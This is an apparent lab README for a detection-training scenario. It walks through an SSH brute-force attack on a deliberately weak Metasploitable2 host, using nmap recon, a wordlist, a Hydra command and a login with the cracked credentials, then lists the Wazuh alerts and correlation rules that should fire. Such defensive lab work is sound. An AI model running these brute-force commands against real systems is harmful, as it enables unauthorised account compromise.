# Scenario 01: SSH Brute-Force

**MITRE ATT&CK technique:** T1110 — Brute Force (Credential Access)
**Target:** Metasploitable2 (intentionally weak SSH creds)
**Difficulty:** beginner

This is the best first scenario: fast to set up, easy to understand, and a
perfect introduction to how Wazuh's `authentication_failures` rule group
works.

## Setup

```bash
cd scenarios/01-ssh-bruteforce
vagrant up
ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Confirm from the target:
```bash
vagrant ssh metasploitable2 -c "sudo systemctl status wazuh-agent"
```

## Attack walkthrough (from Kali)

1. **Recon** — confirm SSH is open:
   ```bash
   nmap -p22 -sV 192.168.56.20
   ```
   **Expected output:**
   ```text
   PORT   STATE SERVICE VERSION
   22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
   ```

2. **Prepare wordlist** — extract `rockyou.txt` if it is still compressed, or build a fast 10-line list for quick testing:
   ```bash
   # Extract rockyou.txt once (if rockyou.txt.gz is present)
   [ -f /usr/share/wordlists/rockyou.txt ] || sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz

   # Or create a tiny lab wordlist so Hydra finishes in seconds
   printf "123456\npassword\nadmin\nletmein\nqwerty\nmsfadmin\n" > /tmp/ssh-pass.txt
   ```

3. **Brute force with Hydra**:
   ```bash
   hydra -l msfadmin -P /tmp/ssh-pass.txt ssh://192.168.56.20 -t 4
   ```
   *(Or swap `/tmp/ssh-pass.txt` for `/usr/share/wordlists/rockyou.txt` for a full dictionary run.)*

   **Expected output:**
   ```text
   [22][ssh] host: 192.168.56.20   login: msfadmin   password: msfadmin
   1 of 1 target successfully completed, 1 valid password found
   ```

4. **Confirm access**:
   ```bash
   ssh msfadmin@192.168.56.20
   ```
   **Expected output:**
   Prompted for `msfadmin@192.168.56.20's password:`, and after entering `msfadmin`, you land on an Ubuntu shell (`msfadmin@msf2-target:~$`).

## What Wazuh should show

- Wazuh's `sshd` and `pam` decoders parse SSH auth logs from `msf2-target` (`agent.id: 001`):
  - **5760** (`sshd: authentication failed.`, level 5) and **5503** (`PAM: User login failed.`, level 5) on each failed attempt.
  - **5712** (`sshd: Multiple authentication failures`, `authentication_failures` group) once Hydra triggers repeated failures in a short window.
  - **5715** (`sshd: authentication success.`, level 3) and **5501** (`PAM: Login session opened.`, level 3) when Hydra/SSH logs in as `msfadmin`.
- A **successful** login immediately after many failures is the real signal of compromise — see `wazuh-rules/ssh-bruteforce-success.xml` for custom correlation rules (**100100** / **100101**, level 15) that alert specifically on that pattern.
- Check the alerts in the dashboard (`https://192.168.56.5:443`): **Threat Hunting / Security Events** → filter `rule.groups: authentication_failed` or `agent.name: msf2-target`.

## Cleanup

```bash
vagrant destroy -f
```
